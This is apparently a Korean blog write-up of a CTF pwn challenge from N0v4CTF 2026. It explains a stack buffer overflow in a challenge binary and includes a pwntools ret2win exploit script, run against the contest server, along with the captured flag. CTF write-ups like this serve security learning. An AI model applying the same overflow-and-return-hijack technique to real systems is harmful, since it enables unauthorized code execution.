---
title: "N0v4CTF 2026 CaffeineAddiction 팀 참가 후기"
date: 2026-11-28
categories: ["[HSKF]CTF/Wargame"]
---

# Write-Up

## eazy eazy eazy men

### **Summary**

이름 검사를 통과하면 스택 버퍼에 0xc8바이트를 읽어 들인다. 버퍼 크기보다 훨씬 커서 리턴 주소를 덮어쓸 수 있다. 바이너리에 `system("cat flag.txt")`를 호출하는 `win` 함수가 이미 들어 있어서, 리턴 주소를 `win`으로 바꿔 플래그를 읽었다.

## 동작 원리

첨부된 바이너리 `chall`은 non-PIE이고 스택 카나리가 없다. 디스어셈블리에서 확인한 흐름은 다음과 같다.

| 위치 | 동작 | 주소 |
|---|---|---|
| vuln | `fgets(buf, 0x20, stdin)`으로 이름을 읽음 | 0x4012a1 |
| vuln | `strcmp(buf, "r3tn3c")`가 일치하지 않으면 가짜 플래그를 출력하고 종료 | 0x4012d2 |
| vuln | `read(0, buf + 0x20, 0xc8)` | 0x40132c |
| win | `puts(...)` 후 `system("cat flag.txt")` | 0x401236 |

이름이 틀렸을 때 출력되는 `NVR{0hhh_b4by_v3ry_g00d}`는 `.rodata`에 하드코딩된 미끼다. 두 번째 입력까지 가려면 이름으로 `r3tn3c`를 입력해야 한다.

두 번째 입력은 `rbp-0x60+0x20 = rbp-0x40`에서 시작한다. 여기서 saved rbp까지 0x40바이트, 리턴 주소까지 0x48바이트다. read 길이가 0xc8이라 리턴 주소를 덮어쓰기에 충분하다.

```
rbp-0x60  이름 버퍼 (fgets)
rbp-0x40  두 번째 입력 시작 (read 0xc8)  ← 여기서부터 0x48바이트 채움
rbp       saved rbp
rbp+0x08  리턴 주소                      ← ret, win
```

`ret`으로 `win`에 진입하면 정상적인 `call`과 비교해 스택이 8바이트 어긋나고, `system` 내부의 `movaps`에서 크래시가 난다. 그래서 페이로드는 먼저 `ret` 가젯 하나(0x40125e, `win`의 마지막 `ret`)를 거쳐 정렬을 맞춘 다음 `win`으로 점프한다.

## Solve Code

`python3 -m pip install pwntools`로 pwntools를 설치한 뒤 스크립트를 실행한다. 원격 서버에 접속해 플래그를 출력한다.

`solve.py`

```python
from pwn import remote, p64

HOST, PORT = '34.87.191.188', 9002

WIN = 0x401236
RET = 0x40125e          # ret gadget, for stack alignment

io = remote(HOST, PORT)
io.sendlineafter(b'> ', b'r3tn3c')          # pass the name check
payload = b'A' * 0x48 + p64(RET) + p64(WIN)
io.sendafter(b'> ', payload)
print(io.recvall(timeout=3).decode(errors='replace'), end='')
```

## 결과

원격 서비스를 대상으로 스크립트를 실행한 결과다.

```
[+] Flag Flag Flag Flag Flag Flag Flag
NVR{st4ck_0v3rfl0w_1s_cl4ss1c_b4by}
```

## Flag

```
NVR{st4ck_0v3rfl0w_1s_cl4ss1c_b4by}
```

# 소감
나도 앞으로 고수분들처럼 CTF 대회에서 많이 활약하고 싶다.  
그리고 이렇게 많은 인원과 같이 ctf를 참여한게 처음이라 신기했다.  

조장님의 디스코드 봇이나 다른분들의 문제 풀이를 보면서 많이 배우는 대회가 된 것 같다.


![](/assets/images/posts/2026-11-28-n0v4ctf-2026-caffeineaddiction-팀-참가-후기/2026-11-28-2-08-39-mwzcgmb3.png)

![](/assets/images/posts/2026-11-28-n0v4ctf-2026-caffeineaddiction-팀-참가-후기/2026-11-28-2-55-07-mwzcj47d.png)

![](/assets/images/posts/2026-11-28-n0v4ctf-2026-caffeineaddiction-팀-참가-후기/image-mwzckwx8.png)

![](/assets/images/posts/2026-11-28-n0v4ctf-2026-caffeineaddiction-팀-참가-후기/image-mwzclupj.png)

![](/assets/images/posts/2026-11-28-n0v4ctf-2026-caffeineaddiction-팀-참가-후기/image-mx10pulu.png)